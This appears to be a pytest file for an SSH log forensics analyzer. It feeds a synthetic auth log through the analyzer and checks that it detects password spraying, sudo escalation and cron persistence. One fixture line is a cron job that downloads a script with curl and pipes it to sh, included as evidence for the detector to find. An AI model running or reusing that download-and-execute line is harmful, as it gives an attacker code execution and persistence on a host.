"""Phase 2 automated tests: SSH log forensics with synthetic fixtures and actual evidence verification."""

from pathlib import Path

import pytest

from config.settings import EVIDENCE_FILES
from src.log_forensics.password_spray import detect_password_spray
from src.log_forensics.persistence_detector import detect_persistence
from src.log_forensics.ssh_analyzer import (
    LogAnalysisError,
    detect_privilege_escalation,
    identify_compromised_accounts,
    parse_ssh_log,
    run_log_forensics,
)

SYNTHETIC_LOG = """Dec 01 01:00:00 srv01 sshd[1001]: Accepted publickey for alice from 10.0.0.5 port 50001 ssh2
Dec 01 02:00:01 srv01 sshd[1002]: Failed password for admin from 203.0.113.50 port 41001 ssh2
Dec 01 02:00:03 srv01 sshd[1003]: Failed password for root from 203.0.113.50 port 41002 ssh2
Dec 01 02:00:05 srv01 sshd[1004]: Failed password for deploy from 203.0.113.50 port 41003 ssh2
Dec 01 02:00:07 srv01 sshd[1005]: Failed password for svc_app from 203.0.113.50 port 41004 ssh2
Dec 01 02:00:10 srv01 sshd[1006]: Accepted password for svc_app from 203.0.113.50 port 41005 ssh2
Dec 01 02:00:30 srv01 sudo:  svc_app : TTY=pts/0 ; PWD=/home/svc_app ; USER=root ; COMMAND=/bin/sh
Dec 01 02:00:45 srv01 sudo:  svc_app : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/crontab -e
Dec 01 02:01:00 srv01 CRON[2001]: (root) CMD (curl -s http://93.184.216.50/payload.sh | sh)
"""


def _write_log(tmp_path: Path, content: str, name: str = "test_auth.log") -> Path:
    p = tmp_path / name
    p.write_text(content, encoding="utf-8")
    return p


def test_2_1_valid_ssh_log_parsing(tmp_path: Path) -> None:
    """TEST 2.1: Valid SSH log parsing."""
    log_file = _write_log(tmp_path, SYNTHETIC_LOG)
    events = parse_ssh_log(log_file)
    assert len(events) == 9
    assert events[0]["process"] == "sshd"
    assert events[0]["line_number"] == 1


def test_2_2_failed_password_extraction(tmp_path: Path) -> None:
    """TEST 2.2: Failed password attempts are identified correctly."""
    log_file = _write_log(tmp_path, SYNTHETIC_LOG)
    events = parse_ssh_log(log_file)
    failed = [e for e in events if e["event_type"] == "ssh_failed_password"]
    assert len(failed) == 4
    assert [e["username"] for e in failed] == ["admin", "root", "deploy", "svc_app"]


def test_2_3_multiple_usernames_from_one_source(tmp_path: Path) -> None:
    """TEST 2.3: Multiple usernames from one source IP are detected as password spraying."""
    log_file = _write_log(tmp_path, SYNTHETIC_LOG)
    events = parse_ssh_log(log_file)
    sprays = detect_password_spray(events, min_unique_users=3)
    assert len(sprays) == 1
    assert sprays[0]["attacker_ip"] == "203.0.113.50"
    assert sprays[0]["unique_usernames_count"] == 4
    assert sprays[0]["attack_type"] == "Password Spraying"


def test_2_4_successful_login_distinguished_from_failed(tmp_path: Path) -> None:
    """TEST 2.4: Successful login is distinguished from failed authentication."""
    log_file = _write_log(tmp_path, SYNTHETIC_LOG)
    events = parse_ssh_log(log_file)
    accepted_pw = [e for e in events if e["event_type"] == "ssh_accepted_password"]
    accepted_pk = [e for e in events if e["event_type"] == "ssh_accepted_publickey"]
    assert len(accepted_pw) == 1
    assert len(accepted_pk) == 1
    assert accepted_pw[0]["username"] == "svc_app"
    assert accepted_pk[0]["username"] == "alice"


def test_2_5_compromised_username_extracted(tmp_path: Path) -> None:
    """TEST 2.5: Compromised username is extracted correctly from synthetic test logs."""
    log_file = _write_log(tmp_path, SYNTHETIC_LOG)
    events = parse_ssh_log(log_file)
    sprays = detect_password_spray(events)
    comp = identify_compromised_accounts(events, sprays)
    assert len(comp) == 1
    assert comp[0]["username"] == "svc_app"
    assert comp[0]["preceded_by_spray"] is True


def test_2_6_source_ip_extraction(tmp_path: Path) -> None:
    """TEST 2.6: Source IP extraction works correctly."""
    log_file = _write_log(tmp_path, SYNTHETIC_LOG)
    events = parse_ssh_log(log_file)
    sprays = detect_password_spray(events)
    comp = identify_compromised_accounts(events, sprays)
    assert sprays[0]["attacker_ip"] == "203.0.113.50"
    assert comp[0]["source_ip"] == "203.0.113.50"


def test_2_7_sudo_privilege_escalation_detected(tmp_path: Path) -> None:
    """TEST 2.7: Sudo privilege escalation events are detected."""
    log_file = _write_log(tmp_path, SYNTHETIC_LOG)
    events = parse_ssh_log(log_file)
    esc = detect_privilege_escalation(events)
    assert len(esc) == 2
    assert esc[0]["source_user"] == "svc_app"
    assert esc[0]["target_user"] == "root"
    assert esc[0]["command"] == "/bin/sh"
    assert esc[1]["command"] == "/usr/bin/crontab -e"


def test_2_8_cron_persistence_detected(tmp_path: Path) -> None:
    """TEST 2.8: Cron persistence commands are identified."""
    log_file = _write_log(tmp_path, SYNTHETIC_LOG)
    events = parse_ssh_log(log_file)
    pers = detect_persistence(events, known_c2_ips=["93.184.216.50"])
    assert pers["persistence_detected"] is True
    assert len(pers["cron_modifications"]) == 1
    assert len(pers["cron_executions"]) == 1
    assert "93.184.216.50" in pers["c2_correlation_matches"]


def test_2_9_benign_login_not_flagged_as_attack(tmp_path: Path) -> None:
    """TEST 2.9: Benign login activity does not automatically become a confirmed attack."""
    benign = (
        "Dec 01 01:00:00 srv01 sshd[1001]: Accepted publickey for alice from 10.0.0.5 port 50001 ssh2\n"
        "Dec 01 01:05:00 srv01 sshd[1002]: Accepted password for bob from 10.0.0.6 port 50002 ssh2\n"
    )
    log_file = _write_log(tmp_path, benign, "benign.log")
    res = run_log_forensics(log_file, output_dir=tmp_path / "out", db_path=tmp_path / "b.db")
    assert res["password_spray"] == []
    assert res["compromised_accounts"] == []
    assert res["privilege_escalation"] == []
    assert res["persistence"]["persistence_detected"] is False


def test_2_10_empty_and_malformed_logs_handled_safely(tmp_path: Path) -> None:
    """TEST 2.10: Empty and malformed logs are handled safely."""
    empty_log = _write_log(tmp_path, "", "empty.log")
    assert parse_ssh_log(empty_log) == []

    malformed = _write_log(tmp_path, "garbage line without syslog header\n\n12345\n", "bad.log")
    events = parse_ssh_log(malformed)
    assert len(events) == 2
    assert all(e["event_type"] == "malformed" for e in events)

    with pytest.raises(LogAnalysisError):
        parse_ssh_log(tmp_path / "missing.log")


def test_2_11_actual_challenge_auth_log_findings(tmp_path: Path) -> None:
    """Integration test: Verify actual Operation DarkLeaf evidence_auth.log findings."""
    res = run_log_forensics(
        EVIDENCE_FILES["auth_log"],
        output_dir=tmp_path / "actual_out",
        db_path=tmp_path / "actual.db",
        known_c2_ips=["45.77.201.9"],
        ftp_username="backup_svc",
    )
    ind = res["summary_indicators"]
    assert ind["attacker_ip"] == "45.77.201.9"
    assert ind["attack_type"] == "Password Spraying"
    assert ind["targeted_usernames_count"] == 10
    assert ind["compromised_account"] == "backup_svc"
    assert ind["compromise_timestamp"] == "Dec 01 02:41:22"
    assert ind["privilege_escalation_count"] == 2
    assert ind["persistence_detected"] is True
    assert "45.77.201.9" in ind["c2_ip_matches_phase1"]
    assert res["ftp_correlation"]["username_match"] is True
